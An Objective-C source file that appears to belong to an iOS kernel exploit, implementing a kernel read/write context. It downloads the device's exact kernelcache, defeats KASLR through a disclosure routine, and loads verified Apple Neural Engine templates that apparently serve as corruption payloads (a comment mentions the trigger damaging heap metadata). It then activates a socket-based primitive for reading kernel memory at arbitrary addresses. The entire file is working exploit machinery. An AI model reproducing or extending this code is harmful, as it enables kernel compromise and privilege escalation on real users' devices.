#import "krw_internal.h"

#import "grabkernel.h"
#import "kaslr_slide.h"

#import <CommonCrypto/CommonDigest.h>
#import <limits.h>
#import <string.h>
#import <sys/sysctl.h>

static const unsigned kKaslrDisclosureTimeoutSeconds = 60;
static const NSTimeInterval kActivationQuiesceTimeout = 180.0;

static NSString* sha256(NSData* data) {
    if (!data || data.length > UINT32_MAX) return @"";
    unsigned char digest[CC_SHA256_DIGEST_LENGTH];
    CC_SHA256(data.bytes, (CC_LONG)data.length, digest);
    NSMutableString* hex = [NSMutableString stringWithCapacity:64];
    for (NSUInteger i = 0; i < sizeof(digest); ++i) {
        [hex appendFormat:@"%02x", digest[i]];
    }
    return hex;
}

static NSString* sysctl_string(const char* name) {
    size_t size = 0;
    if (sysctlbyname(name, NULL, &size, NULL, 0) != 0 || size == 0) return nil;
    NSMutableData* data = [NSMutableData dataWithLength:size];
    if (sysctlbyname(name, data.mutableBytes, &size, NULL, 0) != 0) return nil;
    const uint8_t* bytes = data.bytes;
    while (size && bytes[size - 1] == 0) --size;
    return [[NSString alloc] initWithBytes:bytes length:size encoding:NSUTF8StringEncoding];
}

static BOOL valid_slide_fields(const KRWKernelLayout* layout, uint64_t slide, uint64_t base) {
    uint64_t expectedBase = 0;
    return !__builtin_add_overflow(layout->staticKernelBase, slide, &expectedBase) && slide && slide < 0x100000000ULL && !(slide & 0x3fff) && base == expectedBase;
}

@interface KRWContext ()
@property(nonatomic, readwrite) uint64_t slide;
@property(nonatomic, readwrite) uint64_t runtimeKernelBase;
@property(nonatomic, readwrite) uint64_t scratchAddress;
@property(nonatomic, readwrite, getter=isReady) BOOL ready;
@property(nonatomic, copy, readwrite) NSString* errorMessage;
@end

@implementation KRWContext

#pragma mark - Lifecycle and target

- (instancetype)initWithLogger:(krw_log_block_t _Nullable)logger {
    self = [super init];
    if (self) {
        _logger = [logger copy];
        [self resetSocketCarrierState];
        _transport = [KRWTransport new];
    }
    return self;
}

- (BOOL)isPrimitiveActive {
    return self.ready && [self isStableSocketCarrierActive];
}

- (uint64_t)reversibleScratchBase {
    uint64_t base = 0;
    uint64_t scratchEnd = 0;
    uint64_t reservedEnd = 0;
    if (_target.aneSubtype == 0 || self.scratchAddress == 0 || __builtin_add_overflow(self.scratchAddress, KRWReversibleScratchOffset, &base) ||
        __builtin_add_overflow(self.scratchAddress, _layout.scratchSize, &scratchEnd) || __builtin_add_overflow(base, KRWReversibleScratchSpan, &reservedEnd) || reservedEnd > scratchEnd ||
        KRWReversibleScratchOffset + KRWReversibleScratchSpan > KRWExactBindSentinelVectorOffset) {
        return 0;
    }
    return base;
}

- (NSURL*)kernelcacheCacheURLForMachine:(NSString*)machine build:(NSString*)build {
    NSURL* caches = [[[NSFileManager defaultManager] URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask] firstObject];
    NSURL* directory = [caches URLByAppendingPathComponent:@"Kernelcaches" isDirectory:YES];
    [[NSFileManager defaultManager] createDirectoryAtURL:directory withIntermediateDirectories:YES attributes:nil error:nil];
    NSString* name = [NSString stringWithFormat:@"kernelcache.%@-%@.im4p", machine, build];
    return [directory URLByAppendingPathComponent:name];
}

- (BOOL)downloadKernelcacheToURL:(NSURL*)url machine:(NSString*)machine build:(NSString*)build {
    NSString* board = sysctl_string("hw.target");
    if (!board.length) {
        [self emit:@"KASLR kernelcache download unavailable: hw.target is hidden"];
        return NO;
    }
    [self emit:[NSString stringWithFormat:@"KASLR downloading exact %@/%@ kernelcache (board=%@)", machine, build, board]];
    [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
    BOOL downloaded = grab_kernelcache_for(build, machine, board, url.path);
    NSNumber* size = nil;
    [url getResourceValue:&size forKey:NSURLFileSizeKey error:nil];
    if (!downloaded || size.unsignedLongLongValue < (1ULL << 20)) {
        [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
        [self emit:@"KASLR kernelcache download failed"];
        return NO;
    }
    [url setResourceValue:@YES forKey:NSURLIsExcludedFromBackupKey error:nil];
    [self emit:[NSString stringWithFormat:@"KASLR kernelcache downloaded (%llu bytes)", size.unsignedLongLongValue]];
    return YES;
}

- (void)emit:(NSString*)line {
    if (_logger) _logger(line ?: @"");
}

- (BOOL)fail:(NSString*)message {
    self.errorMessage = message ?: @"unknown failure";
    return NO;
}

- (NSData*)templateNamed:(NSString*)name length:(NSUInteger)length sha:(NSString*)expectedSHA {
    // Standalone builds keep templates in the app bundle. An embedded library
    // can keep them beside its own binary. Check that bundle first, then use
    // the app bundle so neither layout needs a build-specific code path.
    NSURL* url = [[NSBundle bundleForClass:self.class] URLForResource:name withExtension:@"hwx"];
    if (!url) url = [NSBundle.mainBundle URLForResource:name withExtension:@"hwx"];
    NSData* data = url ? [NSData dataWithContentsOfURL:url] : nil;
    if (!data || data.length != length || ![sha256(data) isEqualToString:expectedSHA]) {
        [self fail:[NSString stringWithFormat:@"template %@ identity mismatch", name]];
        return nil;
    }
    uint32_t sourceSubtype = krw_read_u32(data, 8);
    if (krw_read_u32(data, 0) != 0xbeefface || krw_read_u32(data, 4) != 0x80 || !_target.aneSubtype || !sourceSubtype) {
        [self fail:[NSString stringWithFormat:@"template %@ header mismatch", name]];
        return nil;
    }
    if (sourceSubtype != _target.aneSubtype) {
        NSMutableData* retargeted = [data mutableCopy];
        if (!krw_write_u32(retargeted, 8, _target.aneSubtype)) {
            [self fail:[NSString stringWithFormat:@"template %@ architecture retarget failed", name]];
            return nil;
        }
        data = retargeted;
    }
    return data;
}

- (BOOL)loadTemplates {
    if (_target.aneSubtype == 0) {
        return [self fail:@"runtime target is not resolved"];
    }
    _writeTemplate = [self templateNamed:@(_target.maximumWrite.name) length:_target.maximumWrite.size sha:@(_target.maximumWrite.sha256)];
    if (!_writeTemplate) return NO;
    // Reuse one 80 KiB write-model buffer. Repeated allocation can enter
    // libmalloc after the trigger has damaged heap metadata and abort the app.
    // The transport finishes writing the buffer before this method returns,
    // so the next operation can safely reuse it.
    _writeModelScratch = [_writeTemplate mutableCopy];
    if (!_writeModelScratch) return [self fail:@"write model scratch allocation failed"];
    _exactWriteTemplate = [self templateNamed:@(_target.exactWrite.name) length:_target.exactWrite.size sha:@(_target.exactWrite.sha256)];
    if (!_exactWriteTemplate) return NO;
    _zeroTemplate = [self templateNamed:@(_target.zeroWrite.name) length:_target.zeroWrite.size sha:@(_target.zeroWrite.sha256)];
    if (!_zeroTemplate) return NO;
    [self emit:@"KRW model templates verified"];
    return YES;
}

- (BOOL)resolveKernelTargetForMachine:(NSString*)machine build:(NSString*)build aneSubtype:(uint32_t)aneSubtype {
    NSURL* cacheURL = [self kernelcacheCacheURLForMachine:machine build:build];
    BOOL usingCachedKernelcache = [NSFileManager.defaultManager fileExistsAtPath:cacheURL.path];
    KSLideStatus status = KSLideStatusError;
    KSLideResult result = {0};
    NSString* workDirectory = [[[NSFileManager defaultManager] URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask].firstObject path];

    for (NSUInteger attempt = 0; attempt < 2; ++attempt) {
        if (![NSFileManager.defaultManager fileExistsAtPath:cacheURL.path] && ![self downloadKernelcacheToURL:cacheURL machine:machine build:build]) {
            return [self fail:@"could not download the exact-build kernelcache"];
        }
        [self emit:usingCachedKernelcache ? @"KASLR using cached exact-build kernelcache" : @"KASLR exact-build kernelcache ready"];
        [self emit:[NSString stringWithFormat:@"KASLR disclosure and target derivation starting (timeout=%u seconds)", kKaslrDisclosureTimeoutSeconds]];
        status = kslide_resolve(cacheURL.path.fileSystemRepresentation, workDirectory.fileSystemRepresentation, kKaslrDisclosureTimeoutSeconds, &result);
        if (status != KSLideStatusKernelcacheUnavailable || !usingCachedKernelcache) break;
        [self emit:@"KASLR cached kernelcache rejected; downloading a fresh copy"];
        [NSFileManager.defaultManager removeItemAtURL:cacheURL error:nil];
        usingCachedKernelcache = NO;
    }
    if (status != KSLideStatusPass) {
        return [self fail:[NSString stringWithFormat:@"KASLR disclosure did not pass: %s", kslide_last_reason()]];
    }

    _layout = result.kernelLayout;
    NSString* targetError = nil;
    if (!krw_target_configure(&_layout, aneSubtype, &_target, &targetError)) {
        return [self fail:[NSString stringWithFormat:@"kernelcache target derivation failed: %@", targetError ?: @"unknown derived target failure"]];
    }
    if (result.staticKernelBase != _layout.staticKernelBase || !valid_slide_fields(&_layout, result.slide, result.runtimeKernelBase)) {
        return [self fail:@"KASLR fields disagree with the derived target"];
    }

    self.slide = result.slide;
    self.runtimeKernelBase = result.runtimeKernelBase;
    [self emit:@"KASLR resolved; preparing kernel access"];
    [self emit:[NSString stringWithFormat:@"KRW target derived: ANE subtype %u (%@/%@)", aneSubtype, machine, build]];
    return YES;
}

- (BOOL)initialize {
    if (self.ready) return YES;
    NSString* machine = sysctl_string("hw.machine") ?: @"";
    NSString* build = sysctl_string("kern.osversion") ?: @"";
    if (!machine.length || !build.length) {
        return [self fail:@"could not identify the running machine and build"];
    }
    uint32_t aneSubtype = 0;
    NSString* subtypeError = nil;
    if (!krw_read_ane_subtype(&aneSubtype, &subtypeError)) {
        return [self fail:subtypeError ?: @"could not read the ANE CPU subtype"];
    }
    if (![self resolveKernelTargetForMachine:machine build:build aneSubtype:aneSubtype]) return NO;
    if (![self loadTemplates]) return NO;

    uint64_t scratch = 0;
    if (__builtin_add_overflow(_layout.scratchBase, self.slide, &scratch) || !krw_is_kernel_address(scratch) || _layout.scratchSize < 0x3000) {
        return [self fail:@"scratch address overflow"];
    }
    if (![_transport startForTarget:&_target]) {
        return [self fail:_transport.errorMessage];
    }
    [self emit:@"KRW ANE transport ready"];
    self.scratchAddress = scratch;
    self.ready = YES;
    // H12 and plans without a transient zero need the direct exact-write graph.
    if (!_target.transientZeroWrite || _target.aneSubtype == 3) {
        // The socket route needs this 82-field graph before its first read.
        [self emit:@"KRW preparing persistent carrier state"];
        if (![self prepareExactWriteScratch]) {
            self.ready = NO;
            return NO;
        }
    }
    return YES;
}

#pragma mark - Primitive selection

- (BOOL)activatePrimitive {
    if (self.primitiveActive) return YES;
    if (!self.ready) {
        return [self fail:@"primitive activation requires completed initialization"];
    }
    if (![self openStableSocketCarrier]) return NO;
    if (![self quiesceTransportWithTimeout:kActivationQuiesceTimeout]) {
        NSString* transportMessage = self.errorMessage;
        BOOL closed = [self closeStableSocketCarrier];
        return [self fail:[NSString stringWithFormat:@"ANE stop failed: %@; socket cleanup: %@", transportMessage, closed ? @"complete" : self.errorMessage]];
    }
    _socket.aneStopped = _socket.active;
    if (![self isStableSocketCarrierActive]) {
        return [self fail:@"socket primitive did not become active"];
    }
    [self emit:@"KRW carrier selected: socket"];
    return YES;
}

#pragma mark - Selected buffer dispatch

- (BOOL)readAtAddress:(uint64_t)address output:(void*)output size:(size_t)size {
    if (_bulk.active) return [self bulkReadAtAddress:address output:output size:size];
    return [self socketCarrierReadAtAddress:address output:output size:size];
}

- (BOOL)quiesceTransportWithTimeout:(NSTimeInterval)timeout {
    if ([_transport drainPendingUnloadsWithTimeout:timeout]) return YES;
    return [self fail:_transport.errorMessage];
}

@end
